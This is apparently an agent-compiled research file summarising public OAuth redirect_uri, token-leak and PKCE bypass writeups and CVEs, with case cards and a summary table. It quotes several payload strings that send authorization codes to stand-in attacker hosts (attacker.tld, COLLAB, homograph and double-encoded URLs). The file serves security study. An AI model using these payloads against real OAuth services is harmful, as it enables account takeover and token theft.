# OAuth bypass writeups — harvest

Harvest date: 2026-12-08 (IST). Method: `browser.search` + `browser.open` on public
pages only; no sign-in, no credentials. Nothing in this file is invented: where a
primary page was truncated, rate-limited, or silent on a field, that is stated
explicitly instead of filling the gap. Secondary summaries (CyberSIXT, hunt-oauth
skill compilations, ZeroDay Times case studies) are labelled as such where they
are the only source for a detail.

Conventions used in every case card:

- **Flow** — popup / redirect / iframe, as stated in the source read.
- **Credential location** — where the code/token actually sat when stolen
  (query string, URL fragment `#`, `postMessage`/`MessagePort` payload,
  `Referer` header, analytics capture).
- **Gadget / missing validation** — the page, parameter, or check that did the
  leaking / the validation that was absent or too loose.
- **PKCE / state verdict** — what the source read says about PKCE and `state`;
  "not stated in sources read" means exactly that, not "absent".

---

## 1. Booking.com — Facebook social-login chain (Salt Labs)

- **Source URL:** https://salt.security/press-releases/salt-security-uncovers-api-security-flaws-within-booking-com-that-allowed-full-account-takeover-issues-have-been-remediated
- **Secondary source read:** https://zerodaytimes.com/news/booking-com-oauth-account-takeover-in-three-small-gaps-373036855acc/ (case study of the Salt Labs writeup; AI-assisted, reviewed)
- **Researcher:** Aviad Carmel, Salt Labs (named in the ZeroDay Times case study; the Salt press release itself names Salt Labs researchers collectively, and quotes Yaniv Balmas, VP of Research)
- **Year:** disclosed 2 March 2023; ZeroDay Times case study says reported December 2022, fixed within weeks. No public bounty figure in sources read.
- **Target / scope:** any Booking.com user logging in with Facebook; Kayak.com also at risk because it allowed login with Booking.com credentials.
- **Flow:** redirect (Facebook OAuth dialog / social-login flow). Popup vs redirect not distinguished in the press release.
- **Credential location:** Facebook OAuth authorization code, carried in the URL (fragment in the response-mode-switched variant, per the secondary summaries); the code is then exchanged for a session / account takeover.
- **Gadget / missing validation (three gaps, per the secondary case study — the press release itself only says "manipulating certain steps in the OAuth sequence"):**
  1. Redirect registered by origin, not path — Facebook only enforced that the code returned to Booking's account domain (`account.booking.com`); any path there was accepted.
  2. Open redirect on that domain — a settings flow read its next destination from inside its `state` parameter with no allowlist, so aiming the OAuth redirect at that flow (with a response mode that puts the code in the URL fragment) carried the victim's code to an outside site.
  3. Client chose the exchange URI — a stolen code alone failed because Facebook requires the exchange to repeat the original `redirect_uri` and the website sent a fixed one; the Android app's login request carried a result URI the backend used for the exchange, so supplying the malicious link's URI made Facebook accept the code.
  - Hunt-oauth skill summaries of the same writeup phrase gap 1–2 as: `redirect_uri=https://account.booking.com/<open-redirect>?next=https://attacker.tld/cb` plus a `response_type` toggle to leak tokens via fragment. That payload string is from the skill summary, not from the Salt press release text read.
- **PKCE / state verdict:** PKCE not mentioned in sources read. `state` is implicated as the carrier of the open-redirect destination (gap 2 above) — i.e. `state` was not treated as an opaque, server-bound anti-CSRF value in that settings flow; no statement in sources read that `state` validation itself was missing on the OAuth callback.
- **Impact (per press release):** full account takeover, PII exfiltration, booking/cancelling reservations and ordering transport on the victim's behalf; "millions of users could have been at risk"; remediated, no evidence of exploitation in the wild.

## 2. Uber — covert redirect, HackerOne #202781

- **Source URL:** https://hackerone.com/reports/202781 (opened; page returned only metadata — title, reporter, dates, severity, weakness — the report body was not in the fetched text)
- **Secondary source read:** https://cybersixt.com/bounty/reports/202781 ; https://labs.apisec.ai/research/articles/how-oauth-actually-gets-exploited/ ; https://freedium-mirror.cfd/https://medium.com/codetodeploy/four-redirects-one-url-full-account-takeover-an-oauth-chain-autopsy-426b0f65f73f
- **Researcher:** ngalog (per HackerOne page)
- **Year:** reported 2 February 2017; disclosed 25 January 2019. Severity High (7–8.9), weakness "Improper Authentication — Generic", resolved. Bounty hidden on the HackerOne page; the Freedium autopsy says $7,500 — **not re-confirmed from the HackerOne page itself**, treat as secondary.
- **Flow:** redirect (four-hop chain, victim clicks one link).
- **Credential location:** victim's Facebook OAuth token/code, delivered in the URL through the redirect chain and finally to the attacker site (via a `Referer`-driven hop — see below).
- **Gadget / missing validation:**
  - Facebook OAuth app accepted any `redirect_uri` matching `https://auth.uber.com/login?*` — a prefix/wildcard shape, not an exact match; anything after `?` passed.
  - Inside that allowed shape, the `next_url` parameter was attacker-controlled and redirected — to `https://login.uber.com/logout`.
  - `login.uber.com/logout` redirected based on the `Referer` header, landing the token on the attacker site.
  - Chain as stated in the APIsec writeup: Uber trusted any `redirect_uri` matching `https://auth.uber.com/login?*`; the attacker threaded that through `login.uber.com/logout` to land the victim's authorization code on their own endpoint.
- **PKCE / state verdict:** PKCE not mentioned in sources read (2017, pre-PKCE era for this flow). `state` not mentioned in sources read for this report. Note the neighbouring Uber report #206591 (same programme, disclosed same day) is the one where `state` was used as a redirect path instead of a CSRF token — do not conflate it with #202781.
- **Lesson recorded in sources:** a too-broad `redirect_uri` whitelist is only as safe as every redirect primitive on the allowed origin — enumerate `next_url`/`return_to` and `Referer`-driven redirects on the whitelisted host.

## 3. Slack — domain-suffix `redirect_uri` bypass, HackerOne #2575

- **Source URL:** https://hackerone.com/reports/2575 (opened, full report text read)
- **Researcher:** Prakhar Prasad (prakharprasad)
- **Year:** submitted 1 March 2014; triaged same day by Cal Henderson; resolved 13 March 2014; disclosed 29 May 2014.
- **Flow:** redirect (OAuth authorization redirect).
- **Credential location:** OAuth access token, delivered to the attacker-controlled `redirect_uri` once the app is authorised (researcher's words: "leak access_tokens by redirecting to attacker controlled redirect_uri once the app gets authorised … result in an account take over").
- **Gadget / missing validation:** domain-suffix / subdomain confusion — the validator accepted a `redirect_uri` whose host merely suffix-matched the registered host. Researcher's own examples in the report: `http://www.google.com.mx` (`.mx` suffix) was accepted, and `http://www.google.com.attacker.com` was accepted too. Secondary summaries phrase this as an `endsWith()` / suffix-match instead of strict host equality; the report text itself says "the server doesn't block these suffix attacks" without naming the code construct.
- **PKCE / state verdict:** PKCE not mentioned (2014). `state` not mentioned in the report text read. This is the foundational suffix case still cited in modern OAuth training material (per hunt-oauth skill summaries).
- **Bounty:** not stated on the HackerOne page text read.

## 4. pixiv — path traversal in `redirect_uri`, HackerOne #1861974

- **Source URL:** https://hackerone.com/reports/1861974 (attempted open — HackerOne returned "You're sending requests too quickly", so the primary page was **not** read)
- **Secondary sources read:** https://cybersixt.com/bounty/reports/1861974 ; https://Gill-Singh-A.github.io/field-guide/attack-surface/oauth.html ; hunt-oauth skill summaries (multiple mirrors, same text)
- **Researcher:** not named in the sources read.
- **Year:** 2023 per hunt-oauth summaries; $2,000 bounty, ~244–250 upvotes per those summaries. CyberSIXT lists the programme as pixiv, weakness Improper Authorization.
- **Flow:** redirect.
- **Credential location:** authorization `code` in the query string of the redirect landing URL — delivered to an attacker-controlled product page on the same trusted host, then read from Google Analytics real-time (referrer/query capture) on that page.
- **Gadget / missing validation:** `redirect_uri` validation only prefix-checked the allowlisted callback path, so appending `../..` traversed to any page on the same trusted host. Payload as recorded in the field guide: `redirect_uri=https://booth.pm/users/auth/pixiv/callback/../../../../ja/items/ATTACKER_PRODUCT` (booth.pm is the pixiv-ecosystem host in that payload). Hunt-oauth summaries phrase the root cause as: validator inspected the raw string; downstream HTTP/browser handled the `../` traversal and emitted the code to the attacker path. Encoded variant also listed: `redirect_uri=https://legit/cb%2f%2e%2e%2f`.
- **PKCE / state verdict:** PKCE not mentioned in sources read. `state` not mentioned in sources read. The traversal stays on-host, so the bypass needs no host confusion — the sink is a same-host page the attacker can read (their own product page + analytics).
- **Access needed (CyberSIXT):** no account; user interaction needed; victim's object.

## 5. Semrush — IDN homograph `redirect_uri` bypass, HackerOne #861940

- **Source URL:** https://hackerone.com/reports/861940 (opened, full report text read)
- **Researcher:** Yassine Aboukir (signed "Regards, Yassine Aboukir")
- **Year:** 2020 per hunt-oauth summaries (report number 861940; disclosure year not printed on the fetched HackerOne page text). Bounty amount not disclosed in sources read.
- **Flow:** redirect.
- **Credential location:** OAuth authorization `code` in the URL, sent to the homograph domain.
- **Gadget / missing validation:** IDN homograph — the backend validated the `redirect_uri` host as if it were ASCII `semrush.com` but did not normalise Unicode → punycode before comparing, so a lookalike host passed. Researcher's own words: "`semrush.com` is different from `sеmrush.com` because in the latter we used the Cyrillic letter `е` which looks exactly like the latin `e`." Other variants listed in the report: `sémrush.com`, `sêmrush.com`, `sèmrûsh.com`, `šemrush.com`, "etc."
- **Payload (verbatim from report):**
  `https://oauth.semrush.com/oauth2/authorize?response_type=code&scope=user.info,projects.info,siteaudit.info&client_id=seoquake&redirect_uri=https://oauth.šemrush.com/oauth2/success`
  The browser translates `oauth.šemrush.com` to punycode `oauth.xn--emrush-9jb.com`; the attacker registers that punycode domain and receives the code.
- **PKCE / state verdict:** PKCE not mentioned in sources read. `state` not mentioned in sources read.
- **Impact (report):** leaking the user's OAuth code to an attacker-controlled domain, giving unauthorised access to the user's account properties and data.

## 6. Rockstar Games — `Referer` leak, HackerOne #787160

- **Source URL:** https://hackerone.com/reports/787160 (attempted open — HackerOne returned "You're sending requests too quickly", so the primary page was **not** read)
- **Secondary source read:** https://cybersixt.com/bounty/reports/787160
- **Researcher:** not named in the sources read.
- **Year:** disclosed 24 June 2020; severity Medium; weakness listed as Cross-Site Request Forgery on HackerOne (per CyberSIXT index); 112 upvotes. Bounty not stated in sources read.
- **Flow:** redirect / cross-domain navigation — the token is already in the URL when the leak happens; no popup.
- **Credential location:** Facebook OAuth token embedded in the source URI (query/fragment of the callback URL), disclosed in the `Referer` header during navigation to another domain.
- **Gadget / missing validation:** no gadget on the callback itself — the missing control is the `Referer` policy. Navigation between company-owned domains sent the full source URI in the `Referer` header; combined with a separately reported open redirect, the cross-domain hop disclosed the token. Fix stated in the summary: the programme strengthened the `Referer` policy to send only the origin.
- **PKCE / state verdict:** PKCE not mentioned in sources read. `state` not mentioned in sources read.
- **Related Rockstar reports in the same family (from the CyberSIXT index, same programme):** #482743 "Facebook OAuth Code Theft through referer leakage on support.rockstargames.com" (19 Feb 2019, Medium, 71 upvotes); #342709 "Smuggle SocialClub's Facebook OAuth Code via Referer Leakage" (23 Oct 2018, $750); #809691 and #870062 — `Referer` leakage in the language changer, "may lead to FB token theft" (24 Jun 2020); #655288 image-injection on the screenshot viewer (same date batch). The language-changer variant is the "change language → token in Referer" pattern cited in hunt-oauth Scenario 3.

## 7. Trace37 — PKCE bypass (attacker-controlled `code_challenge`)

- **Source URL:** https://labs.trace37.com/blog/pkce-bypass-oauth-account-takeover/ (opened, full text read; published 2026-02-27)
- **Companion source read:** https://labs.trace37.com/blog/messageport-ato/ (opened, full text read; the MessagePort half of the same chain, rated Critical CVSS 9.3)
- **Researcher:** Trace37 Labs (author unnamed in the pages read); target is an unnamed large e-commerce platform, vendor name withheld until the fix is deployed.
- **Year:** 2026.
- **Flow:** iframe (hidden 1×1 iframe in the companion post) and SSO popup — the PKCE post describes "parent page opens SSO popup/iframe with an authorization URL"; the companion post is explicit: hidden iframe, zero-click with an active session, ~15 seconds to takeover.
- **Credential location:** authorization `code` delivered to the parent via `MessagePort` (`{type: "login_success", code: "AUTH_CODE"}`), then exchanged server-side for a session JWT.
- **Gadget / missing validation:**
  - PKCE pair generated client-side and stored in `localStorage` as a base64 JSON blob (12-hour TTL); verifier 43-char random alphanumeric; challenge `hex(SHA-256(verifier))` — hex-encoded, not standard base64url.
  - The code returned by the SSO is bound to whatever `codeChallenge` was in the URL when the SSO page loaded. The attacker hosts the page that opens the SSO, so the attacker supplies their own `codeChallenge` and knows the matching `codeVerifier`.
  - Exchange endpoint: POST with `code` + `state` + `codeVerifier` → session JWT. Error fingerprinting showed `codeVerifier` is mandatory ("codeVerifier cannot be empty"), so there is no "PKCE optional" fallback — Path A (no challenge + arbitrary verifier) failed with "Token generation failed"; Path B (attacker-controlled challenge) succeeded.
  - Companion-post flaws that make the code stealable in the first place: (1) no `X-Frame-Options` / `frame-ancestors` — any site can embed the SSO; (2) SSO broadcasts readiness via `postMessage(..., "*")` and `checkPassPort(e)` validates `e.data` (a predictable static passport string baked into the public JS bundle) but never checks `e.origin`, so any origin can inject a `MessagePort` — and `MessagePort` messages carry no `event.origin` by design, so the transfer step is the only trust boundary; (3) the PKCE paradox (below).
- **PKCE verdict:** **Bypassed, not absent.** PKCE was enforced and cryptographically sound; it failed because the attacker controlled the authorization request itself. Author's line: "PKCE protects the code in transit. It does NOT protect against an attacker who controls the authorization request itself." Fix proposed in the post: validate the origin of the authorization request, bind the code challenge to the client (server verifies the challenge came from a registered client), `frame-ancestors` CSP, `X-Frame-Options: DENY`.
- **State verdict:** `state` **was** validated — but it does not save the flow. The platform exposes an unauthenticated endpoint returning a CSRF `state` value + session cookie (static API key in the query string, 30-minute TTL); the attacker simply calls it themselves and supplies their own fresh `state` + session at exchange time. Error table: "CSRF check failed" = state/session mismatch; "Session expired" = cookie TTL exceeded. So `state` binds the exchange to *a* session, not to the victim's session — the attacker brings their own.
- **Other notes from the post:** CORS on the exchange endpoint does not help — exchange from the attacker's server (curl/backend); codes expire quickly, so the author used a polling script exchanging within seconds (chain under 2 seconds from theft to JWT in the PKCE post; ~15 seconds end-to-end in the companion post).

## 8. Reddit — Sign in with Apple, HackerOne #1567186 (Frans Rosén, $10,000)

- **Source URL:** https://hackerone.com/reports/1567186 (opened; page returned title only — the report body was not in the fetched text)
- **Secondary sources read:** https://hexbrainai.com/report/1567186 (full report mirror: Valid, Critical, 509 upvotes, disclosed 2 Aug 2022); https://infosecwriteups.com/this-is-how-he-could-hijack-reddit-accounts-with-just-one-click-a-10-000-bug-bounty-7fd8d54d5582 (linked as the writeup URL in skill summaries; the HexBrain mirror carries the report text itself); https://masimshahzad.medium.com/oauth-account-hijacking-the-dirty-dancing-token-leak-ef718c358d9a ("dirty dancing" case study of Rosén's July 2022 research)
- **Researcher:** Frans Rosén, Detectify.
- **Year:** 2022; $10,000 bounty, Critical, 509 upvotes.
- **Flow:** popup (Apple sign-in popup; Reddit normally uses `response_mode=web_message` to receive the result as a `postMessage` from the login popup).
- **Credential location:** `code` + `id_token` (+ `access_token` in the summary's rendering) in the URL **fragment** of the main window: `https://reddit.com/#state=xxx&code=xxx&access_token=xx`.
- **Gadget / missing validation:**
  - `response_type` / `response_mode` switch: the attacker changes `response_type` from `code` to `code+id_token` and forces `response_mode` to `fragment`. Reddit expected tokens only via `web_message`, but the other response modes in Apple ID were never disabled — "Reddit is not expecting to get any sensitive tokens in the URL fragment."
  - Attacker-prepared `state`: the attacker generates a `state` parameter from their own Apple sign-in flow with Reddit and attaches it to the victim's page — this is what lets the attacker later use the stolen code.
  - `www.redditmedia.com` sandbox gadget: an intentional JS sandbox that uses `window.name` of the frame to pass over query parameters (including the fragment) for the current URL in Reddit's main window. The sandbox JS rebuilds the Apple sign-in link tainted with the attacker's `state` and the switched response type/mode. An XSS on `www.redditmedia.com` in the first window, same-origin with the iframe, can ask for the `window.name` of the iframe in the main window and steal the URL carrying the tokens.
  - `redirect_uri` in the Apple OAuth app for Reddit allowed `https://reddit.com` only as the return page; with `response_mode=web_message` the `redirect_uri` "doesn't really matter", since the whole origin `https://reddit.com` is allowed to get the `postMessage`.
  - One click by the victim; the attacker then posts the stolen code via `postMessage` from their own Apple-ID sign-in popup to sign in as the victim.
- **PKCE verdict:** PKCE not mentioned in the sources read for this report. The "dirty dancing" case study notes generally that PKCE does not stop this class, since the attacker starts the flow with their own code challenge — that is a general observation about the technique family, not a claim about Reddit's implementation.
- **State verdict:** `state` **weaponised, not bypassed by omission.** The attacker supplies their own valid `state` (generated from their own flow); the victim's flow completes with the attacker's `state`, which is what makes the stolen code usable by the attacker. This is the inverse of the usual missing-`state` CSRF — here `state` is present and attacker-controlled.
- **Nonce verdict:** `nonce` not mentioned in sources read for this report.
- **Mitigations noted in the secondary autopsy:** strip the fragment before sending the URL to the sandbox; restrict the `redirect_uri` to a page that can't run attacker JavaScript.

## 9. Facebook — Amol Baikar, $55,000 (`xd_arbiter` / cross-domain helper)

- **Source URL (primary writeup):** "Facebook OAuth Framework Vulnerability", published 1 March 2020 — the original domain no longer hosts the post; an archived copy is cited by the secondary sources below. The primary was **not** directly read.
- **Secondary sources read:** https://zerodaytimes.com/news/facebook-oauth-bug-the-55-000-token-leak-b45ed0d6d2c4/ ; https://masimshahzad.medium.com/facebook-oauth-bug-the-55-000-token-leak-b45ed0d6d2c4 ; https://blog.gridinsoft.com/vulnerability-in-oauth-protocol-allows-hacking-any-facebook-account/
- **Researcher:** Amol Baikar.
- **Year:** 2020 (writeup 1 March 2020; Facebook fixed the issues in December 2019 and January 2020). Bounty $55,000 combined (finding + bypass of the first fix), described by the researcher as the highest bounty for a client-side account takeover at that time.
- **Flow:** hidden iframe — no click, no consent prompt; "visit the wrong web page while logged in to Facebook" was enough.
- **Credential location:** access token in the URL **fragment** (where tokens travel in the implicit flow), handed to the attacker's page via `postMessage`.
- **Gadget / missing validation:**
  - The Facebook JS SDK fetched tokens through an endpoint whose return address was a cross-domain helper file on Facebook's static domain, allowed by default for every app.
  - The check on that return address was loose: the helper's name had to appear, but extra path segments after it were accepted — so the return address could be extended to serve a different script on the same static domain instead of the helper.
  - That other script read the page fragment and posted it to the parent window addressed to **any origin** (`postMessage` with wildcard target).
  - Chain: malicious page loads the token flow in a hidden frame (the flow could be framed) → return address points at the allowed helper path, extended so it serves the chatty script → script hands the fragment, token included, to the attacker's page.
  - Bypass of the first fix: weeks later Baikar showed the main OAuth dialog could still reach the same script through a lightweight mobile subdomain that redirected. Final fix: require the exact helper file, block redirects to it, remove the script. Facebook deprecated the vulnerable endpoint within hours of the first report.
  - **Name caveat:** the task label for this case is "`xd_arbiter`". The sources read describe the gadget only as "a cross-domain helper file on Facebook's static domain" and do not name the file. The name `xd_arbiter` was **not verified in the sources read** and is therefore not asserted here — it is recorded only as the task's label for this case.
- **PKCE / state verdict:** PKCE not mentioned in sources read (implicit-flow token leak; PKCE is a code-flow control). `state` not mentioned in sources read.
- **Impact (secondary sources):** tokens for first-party apps carried broad privileges — the researcher showed they could add a recovery phone number, i.e. full takeover even of content marked "Only me"; reachable apps included Instagram, and the writeup is described as affecting "Login with Facebook" generally (Gridinsoft: the flaw had existed for about 10 years).

---

## 10. Other `redirect_uri` bypass families found while harvesting

These are not separate full case cards — each is a family attested in at least one
source read above (or in the extra sources listed), with its anchor case.

### 10a. Prefix / `startswith` — extra path

- **Pattern:** validator does a prefix check, so `https://app.tld/callback/extra` is accepted and the code lands on the extra path.
- **Sources read:** https://webverselabs-pro.com/learn/oauth/redirect_uri-manipulation ; https://pwnversity.online/en/web/web-oauth/ ; hunt-oauth skill payload tables. WebVerse's test: submit the registered value, then probe variations; an appended `/extra` being accepted is "the green light".
- **Credential location:** `code` in the query string at the attacker-chosen extra path.
- **Missing validation:** exact-match comparison replaced by `startswith` / prefix match. RFC 9700 (Jan 2025) mandates exact string matching except for `localhost` ports on native apps (per the assumed-breach / DEV.to sources read).

### 10b. Userinfo `@` trick

- **Pattern:** `https://legit.com@attacker.com/callback` — the browser / URL parser reads `legit.com` as userinfo and `attacker.com` as the real host; a validator that only checks the string contains `legit.com` is fooled.
- **Anchor cases in sources read:** HackerOne #108113 (userinfo `@` trick; also a non-ASCII variant `https://COLLAB%ff@legit/cb` that "flips authority"), per the Gill-Singh-A field guide; HackerOne #665651 (below).
- **Sources read:** https://Gill-Singh-A.github.io/field-guide/attack-surface/oauth.html ; https://webverselabs-pro.com/learn/oauth/redirect_uri-manipulation ; https://pwnversity.online/en/web/web-oauth/
- **Missing validation:** "contains" / substring check on the raw string instead of parsing the URL and comparing the host.
- **PKCE / state verdict:** not stated in sources read for these reports.

### 10c. Open redirect on the whitelisted host (exact match still loses)

- **Pattern:** `redirect_uri` validation is correct (exact match), but the registered host itself hosts an open redirect, so the AS approves the request and the second hop delivers the code to the attacker. RFC 9700 validates the registered URI, not the final destination after the redirect (DEV.to source read).
- **Anchor case:** HackerOne **#665651**, cloud.gov (GSA) — `login.fr.cloud.gov` was correctly registered and validation worked; the same domain's `/oauth/authorize` endpoint accepted a `redirect` parameter without its own validation and the authorization code was exfiltrated to the researcher's host. Severity High, bounty $750 (per DEV.to source: https://dev.to/rxkov/oauth-20-redirecturi-open-redirect-and-pkce-observable-pre-conditions-before-exploitation-4646).
- **Other anchors in sources read:** X/Periscope **#110293** — path-only `callback_url` + open redirect (`redirect_uri=/a/../../login?next=//COLLAB`); X **#131202** (origin-only `redirect_uri` + subdomain open redirect → token in `Referer`); cs.money **#905607** — triple-slash open redirect `cs.money///attacker.com` carried the token in a fragment; PortSwigger lab pattern (logicbreaker writeup): `redirect_uri` at `/oauth-callback/../post/next?path=https://exploit-server/...` — path traversal *into* the blog's open redirect, token fragment forwarded.
- **Sources read:** DEV.to link above; https://logicbreaker.sh/writeup/stealing-oauth-access-tokens-via-an-open-redirect ; Gill-Singh-A field guide.
- **Credential location:** `code` (query) or `access_token` (fragment, implicit flow) at the attacker's host after the second hop.

### 10d. Case-shift / redirect-URI quirks (dirty dancing)

- **Pattern:** providers tolerating redirect-URI quirks such as different letter case; combined with a `state` value that does not belong to the victim or a switched response type, the victim lands on an error/sign-in page with a live code/token still in the address bar, where a leaky script or weak `postMessage` listener hands it over.
- **Source read:** https://masimshahzad.medium.com/oauth-account-hijacking-the-dirty-dancing-token-leak-ef718c358d9a (Frans Rosén, "dirty dancing", July 2022). Rosén's three families: postMessage listeners with weak origin checks that echo the URL; XSS on a sandbox/third-party domain that can reach the window; third-party APIs (analytics storage, chat widget) that store the URL where an attacker can read it.
- **Credential location:** code/token left in the URL on a failed sign-in (error page), read by a third-party script / `postMessage` echo.
- **PKCE verdict (general, per that source):** PKCE does not stop it, since the attacker starts the flow with their own code challenge. Same initiation-control point as Trace37 §7.
- **Fixes noted in the source:** treat every sign-in page as sensitive including error pages; scrub credentials on failure (redirect to a clean URL before rendering); exact-origin allowlists for `postMessage`, never reply with location data; accept only the response type/mode actually used.

### 10e. Double-encoding / parser differential

- **Pattern (Voorivex, per DEV.to source read):** `redirect_uri=https%3A%2F%2Fapp.example.com%2523%40attacker.com%2Fcb` — after one decode the validation layer reads `%23@` and keeps `app.example.com` as host; the browser applies a second decode at redirect time and `#` turns everything after it into `location.hash`, where the authorization code is exposed to scripts on the attacker's domain.
- **Source read:** DEV.to link in §10c. Payload is from that source; no separate HackerOne number was given for it in the source read.

### 10f. Regex / unescaped-dot `redirect_uri` (Authentik CVE-2024-52289)

- **Pattern:** redirect URIs checked by regex comparison without escaping; the `.` in `app.example.com` becomes a wildcard, so an attacker registers e.g. `fooaexample.com` (for registered `https://foo.example.com`) and passes validation. Also: when no Redirect URIs are configured, authentik used the first received `redirect_uri` as allowed, without escaping regex-special characters.
- **Source read:** https://sec.midnightbsd.org/advisory/goauthentik (advisory text for CVE-2024-52289 and CVE-2024-23647). Disclosure credited to Lukas, Omegapoint (per hunt-oauth skill summaries). Fixed in authentik 2024.8.5 / 2024.10.3; GHSA-3q5w-6m3x-64gj.
- **Missing validation:** `re.match()` without `re.escape()` (per DEV.to source read, which dates the patch to October 2024).

### 10g. PKCE downgrade — drop `code_challenge` / drop `code_verifier`

- **Pattern:** initiate authorization without `code_challenge`, or exchange a code without `code_verifier`; the server silently proceeds instead of refusing (fail-open).
- **Anchor CVEs (sources read: MidnightBSD advisory + hunt-oauth skill summaries + https://www.assumed-breach.com/blog/oauth-redirect-uri):**
  - **CVE-2024-23647** (Authentik): removing `code_challenge` from the authorization request means authentik skips the PKCE check; fixed 2023.8.7 / 2023.10.7. Consequence per advisory: circumvents PKCE protection against CSRF and code injection.
  - **CVE-2023-48228** (Authentik): PKCE bypass by omitting `code_verifier` at the token endpoint.
  - **CVE-2024-22258** (Spring Authorization Server): PKCE downgrade for confidential clients; fixed 1.2.3 / 1.1.6 / 1.0.6.
  - **CVE-2025-4144** (Cloudflare workers-oauth-provider): PKCE downgrade in the same library as CVE-2025-4143 (missing `redirect_uri` validation, fixed v0.0.5).
- **Distinction from Trace37 (§7):** downgrade = the server fails to enforce PKCE at all; Trace37 = the server enforces PKCE, but the attacker supplies both sides of the pair. Both end in the same place (stolen code is redeemable); the fix differs (enforce PKCE vs bind the challenge to the registered client / origin).

### 10h. Shared-proxy `returnUrl` (Expo, CVE-2023-28131)

- **Pattern:** a shared OAuth redirect proxy trusts a request-supplied return destination instead of the client's registered callback.
- **Source read:** https://salt.security/blog/a-new-oauth-vulnerability-that-may-impact-hundreds-of-online-services (Salt Labs); https://www.sentinelone.com/vulnerability-database/cve-2023-28131/ ; https://security.snyk.io/vuln/SNYK-JS-EXPO-13559201
- **Researcher:** Salt Labs. **Year:** 2023 (CVE published 24 Apr 2023; CVSS 9.6, CWE-522). Affected: `expo-auth-session` / AuthSession Redirect Proxy (`auth.expo.io`), all versions using the proxy; hundreds of third-party sites/apps.
- **Flow:** redirect through the shared proxy (social sign-in with Google/Facebook/Apple/Twitter via Expo).
- **Credential location:** OAuth code/token forwarded by the proxy to the attacker-supplied destination.
- **Gadget / missing validation:** the proxy trusted a `returnUrl` value and turned it into the destination for the OAuth response (hunt-oauth summary payload: `returnUrl=https://attacker.tld`); Snyk's wording: `auth.expo.io` stored an app's callback URL before the user explicitly confirmed they trusted it. Victim clicks a crafted link; tokens delivered to the attacker domain.
- **Fix (sources):** hotfix within a day requiring user confirmation of unverified callback URLs; proxy service deprecated (SDK 48, 26 Feb 2023 per summaries); migrate to direct OAuth flows / own deep links, stop using `useProxy`.
- **PKCE / state verdict:** not stated in sources read.

### 10i. Missing `state` (CSRF) — the family, not a single case

- **Pattern:** authorization endpoint does not require or validate `state` → attacker initiates a flow with their own account and gets the victim's session to complete it (login CSRF / account linking), or replays a captured code.
- **Sources read:** hunt-oauth skill methodology (test: remove `state` entirely; reuse a fixed `state` across sessions; check server-side vs client-side validation); Gill-Singh-A field guide (drop `state`, replay a `code` twice at the token endpoint); Slack's own history is cited in the SlideShare source as "Missing 'state' parameter … in Slack" with a HackerOne link, but the report number was not readable in the fetched text — **not asserted here**.
- **Neighbouring anchor in sources read:** Uber **#206591** — `state` used as a redirect path instead of a CSRF token (modify `state`, steal the token).
- **Nonce verdict:** no standalone `nonce`-replay case was found in the sources read. `nonce` appears only as a methodology item (capture a nonce from one flow, try replaying it; check it is validated after token exchange; test extraction via referrer leak). Recorded here as a gap, not a case.

---

## Summary table

| # | Case | Researcher | Year | Flow | Credential + location | Gadget / missing validation | PKCE | `state` |
|---|---|---|---|---|---|---|---|---|
| 1 | Booking.com / Facebook | Aviad Carmel (Salt Labs) | 2023 | redirect | FB OAuth code, URL (fragment variant) | Origin-only redirect registration + open redirect via `state` param + client-chosen exchange URI | not stated | carrier of open-redirect dest.; callback validation not stated |
| 2 | Uber #202781 | ngalog | 2017 / disclosed 2019 | redirect | FB OAuth token, URL through chain | Wildcard `redirect_uri` `auth.uber.com/login?*` + `next_url` + `Referer`-driven logout redirect | not stated (pre-PKCE flow) | not stated |
| 3 | Slack #2575 | Prakhar Prasad | 2014 | redirect | access_token, attacker `redirect_uri` | Suffix match (`.mx`, `.attacker.com` accepted) | n/a (2014) | not stated |
| 4 | pixiv #1861974 | not named in sources read | 2023 | redirect | auth code, query string on attacker product page (booth.pm) | Prefix-only path check; `../..` traversal; GA capture | not stated | not stated |
| 5 | Semrush #861940 | Yassine Aboukir | 2020 | redirect | auth code, URL to homograph host | No Unicode→punycode normalisation; Cyrillic `е` etc. | not stated | not stated |
| 6 | Rockstar #787160 | not named in sources read | 2020 | redirect / nav. | FB OAuth token, source URI | Full-URI `Referer` + separate open redirect; fix = origin-only Referer | not stated | not stated |
| 7 | Trace37 PKCE bypass | Trace37 Labs | 2026 | iframe / popup | auth code via `MessagePort`; session JWT after exchange | Attacker-controlled `codeChallenge`; `checkPassPort` checks data not origin; no framing protection | **enforced but bypassed** (attacker owns both sides) | validated, but attacker obtains own fresh `state` — binds exchange to attacker's session |
| 8 | Reddit #1567186 | Frans Rosén | 2022 | popup | `code`+`id_token`, URL fragment `reddit.com/#…` | `response_type` `code`→`code+id_token`, `response_mode`→`fragment`; `redditmedia.com` `window.name` + XSS | not stated (family note: PKCE doesn't stop initiation control) | **attacker-supplied own `state`** — weaponised, not omitted |
| 9 | Facebook / Baikar | Amol Baikar | 2020 | hidden iframe | access_token, URL fragment | Loose return-address check (extra path segments) + wildcard-`postMessage` script on static domain; bypass via mobile-subdomain redirect | not stated (implicit flow) | not stated |
| 10a | Prefix / extra path | — (family) | — | redirect | code, query at extra path | `startswith` instead of exact match | — | — |
| 10b | Userinfo `@` | — (family; #108113, #665651) | — | redirect | code/token, attacker host | "contains" check; userinfo parsed as host by browser | not stated | not stated |
| 10c | Open redirect on whitelisted host | — (family; #665651 $750, #110293, #131202, #905607) | — | redirect | code (query) / token (fragment) after 2nd hop | Exact match passes; registered host's own open redirect finishes the job | — | — |
| 10d | Case-shift / dirty dancing | Frans Rosén | 2022 | popup / redirect | code/token left in URL on error page | Case-tolerant redirect-URI quirks + leaky script / weak `postMessage` | doesn't stop initiation control (general) | attacker `state` / mismatched `state` strands victim on error page |
| 10e | Double-encoding | Voorivex | — | redirect | code, `location.hash` | Validation decodes once, browser decodes twice (`%2523%40`) | — | — |
| 10f | Authentik regex | Lukas (Omegapoint) | 2024 | redirect | code, attacker host | Unescaped `.` in regex; `fooaexample.com` passes for `foo.example.com` | — | — |
| 10g | PKCE downgrade | — (Authentik / Spring / Cloudflare) | 2023–2025 | redirect | code, redeemable without verifier | Drop `code_challenge` (CVE-2024-23647) or `code_verifier` (CVE-2023-48228); fail-open | **not enforced** (downgrade) | — |
| 10h | Expo CVE-2023-28131 | Salt Labs | 2023 | redirect via proxy | code/token, attacker `returnUrl` | Shared proxy trusts request-supplied `returnUrl` | not stated | not stated |

## New patterns found (relative to the nine named cases)

